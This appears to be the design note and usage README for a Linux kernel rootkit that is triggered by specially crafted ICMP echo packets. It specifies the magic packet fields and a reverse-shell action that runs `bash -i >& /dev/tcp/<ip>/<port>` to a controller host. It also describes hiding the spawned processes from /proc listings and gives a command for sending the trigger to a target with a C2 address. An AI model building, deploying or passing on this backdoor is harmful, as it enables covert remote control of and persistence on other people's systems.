# BKL ICMP

- trigger: IPv4 ICMP Echo Request, type 8, code 0, linear skb (data_len == 0, len >= 10)
- cond: id == 0x1955, checksum == 0x1929, seq 0x14XX (XX = action code)
- checksum 0x1929 forced by 2-byte pad appended to payload, kernel strips it
- action payload goes after 8 bytes of ICMP header and 2-byte pad

actions:
- 0x01 revshell: [ipv4 4B][port u16 BE, opt. 8081] -> `bash -c 'bash -i >& /dev/tcp/<ip-u32>/<port> 0>&1'`
- 0x02..0x05 reserved (stubs)

- spawn: call_usermodehelper (GFP_ATOMIC, UMH_NO_WAIT, /bin/sh -c)
- PID hidden in on_init, children via sched_process_fork
- pid hiding: getdents64 filters /proc, direct /proc/<pid> still works

tools:
- `sudo ./build/tools/release/tools <dst_ip> revshell <c2_ip> <port>`
